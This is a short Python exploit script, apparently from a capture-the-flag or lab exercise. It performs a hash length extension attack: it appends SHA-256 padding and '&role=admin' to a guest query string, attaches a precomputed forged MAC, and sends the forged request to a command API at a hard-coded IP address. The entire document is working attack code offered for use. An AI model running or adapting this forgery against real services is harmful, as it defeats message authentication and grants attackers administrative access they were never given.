import requests
from urllib.parse import quote_from_bytes

msg = (
    b"user=guest&action=view&role=user"
    + bytes.fromhex("80000000000000000000000000000180")
    + b"&role=admin"
)

mac = "35186feb297d280bef858c4f6dd7678796ebdef208a4c4971b289d17d7e6d207"

base = "http://2.29.10.21:5000/api/command"

encoded_msg = quote_from_bytes(msg, safe="")

url = f"{base}?message={encoded_msg}&mac={mac}"

print(url)

r = requests.get(url)

print("STATUS:", r.status_code)
print("RESPONSE:", r.text)